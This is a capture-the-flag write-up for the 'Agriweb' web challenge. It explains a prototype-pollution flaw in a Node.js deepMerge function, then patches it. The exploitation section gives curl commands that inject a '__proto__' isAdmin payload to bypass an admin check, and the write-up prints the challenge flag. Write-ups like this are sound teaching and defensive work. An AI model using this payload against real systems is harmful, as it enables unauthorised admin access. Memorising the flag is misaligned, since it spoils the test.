# Agriweb :  WRITEUP.md

## Technical Deep-Dive

### Challenge Details
- **Name:** Agriweb
- **Difficulty:** Easy
- **Category:** Secure Coding / Web
- **XP:** 260
- **Target:** `154.57.164.78:31005`
- **Flag:** `HTB{pr0totyp3_p0llut10n_t0_4uth_byp4s5}`

---

## 1. Reconnaissance

### Port Scan
```bash
nmap -sT -sV -Pn -p 31005 154.57.164.78
```
Result: Only port `31005/tcp` open, running `nginx 1.28.0` serving an HTTP application.

### Application Fingerprint
The landing page (`http://154.57.164.78:31005/`) is an HTB Editor :  a file-explorer style IDE for the challenge source. The Vite SPA bundle (`/assets/index-Ck7fU8KD.js`) reveals the backend API structure:

| Endpoint | Method | Description |
|----------|--------|-------------|
| `/api/directory` | GET | List project file tree |
| `/api/file?path=` | GET | Read a file's content |
| `/api/create-file` | POST | Create a new file |
| `/api/delete` | DELETE | Delete a file |
| `/api/restart` | POST | Restart the challenge server |
| `/api/verify` | GET | Check if vulnerability is patched |
| `/api/upload` | POST | Upload files |

The backend routes are mounted under `/challenge/`:
- `POST /challenge/api/register`
- `POST /challenge/api/login`
- `POST /challenge/api/profile` (authenticated)
- `GET /challenge/api/user` (authenticated)
- `POST /challenge/api/settings` (authenticated)
- `GET /challenge/admin` (authenticated + admin)

---

## 2. Source Code Analysis

### Vulnerable Function :  `routes/profile.js`
```js
export function deepMerge(target, source) {
  for (let key in source) {
    if (source[key] && typeof source[key] === 'object' && !Array.isArray(source[key])) {
      if (!target[key]) target[key] = {};
      deepMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
```

No key filtering. When `source` contains `"__proto__": { "isAdmin": true }`:
1. `key = "__proto__"`, `source["__proto__"] = { isAdmin: true }` (an object)
2. `target["__proto__"]` resolves to `Object.prototype` (the shared prototype)
3. Recursive call: `deepMerge(Object.prototype, { isAdmin: true })`
4. `Object.prototype.isAdmin = true` :  every object in the Node.js process now inherits `isAdmin: true`

### Authentication Middleware :  `app.js`
```js
const isAdmin = (req, res, next) => {
  if (!req.user.isAdmin) {
    return res.status(403).json({ success: false, error: 'Not authorized' });
  }
  next();
};
```
`req.user` is `{ id, username, role: 'farmer' }` :  no `isAdmin` own property. After pollution, `req.user.isAdmin` resolves to `true` via `Object.prototype.isAdmin`, bypassing the check.

### Admin Route :  `app.js`
```js
app.get('/challenge/admin', authenticate, isAdmin, (req, res) => {
  res.sendFile(path.join(__dirname, './templates/admin.html'));
});
```

---

## 3. Exploitation

### Step 1 :  Register
```bash
curl -X POST http://154.57.164.78:31005/challenge/api/register \
  -H 'Content-Type: application/json' \
  -d '{"username":"operator","email":"operator@test.com","password":"Operator123"}'
# {"success":true,"user":{"id":2,"username":"operator","role":"farmer"}}
```

### Step 2 :  Login (capture `auth_token` cookie)
```bash
curl -c cookies.txt -X POST http://154.57.164.78:31005/challenge/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"operator","password":"Operator123"}'
```

### Step 3 :  Pollute the prototype
```bash
curl -b cookies.txt -X POST http://154.57.164.78:31005/challenge/api/profile \
  -H 'Content-Type: application/json' \
  -d '{"favoriteCrop":"wheat","experienceLevel":"intermediate","farmSize":501,"__proto__":{"isAdmin":true}}'
# {"success":true,"message":"Profile updated successfully",...}
```

### Step 4 :  Access admin dashboard
```bash
curl -b cookies.txt http://154.57.164.78:31005/challenge/admin
```
The `isAdmin` middleware passes; `templates/admin.html` is served.

### Step 5 :  Extract flag
```bash
curl -s -b cookies.txt http://154.57.164.78:31005/challenge/admin | grep -oE 'HTB\{[^}]+\}'
# HTB{pr0totyp3_p0llut10n_t0_4uth_byp4s5}
```

---

## 4. Remediation

Patch `deepMerge` in `routes/profile.js` to skip dangerous keys:

```js
export function deepMerge(target, source) {
  for (let key in source) {
    if (key === '__proto__' || key === 'constructor' || key === 'prototype') {
      continue;
    }
    if (source[key] && typeof source[key] === 'object' && !Array.isArray(source[key])) {
      if (!target[key]) target[key] = {};
      deepMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
```

Defense-in-depth: use `Object.create(null)` for user-controlled merge targets, freeze `Object.prototype`, and enforce strict input schemas on all mutation endpoints.

---

## 5. Verification
After patching, repeat Step 3. `req.user.isAdmin` must remain `undefined` and `GET /challenge/admin` must return 403 / access denied. The `/api/verify` endpoint should then report the vulnerability as patched.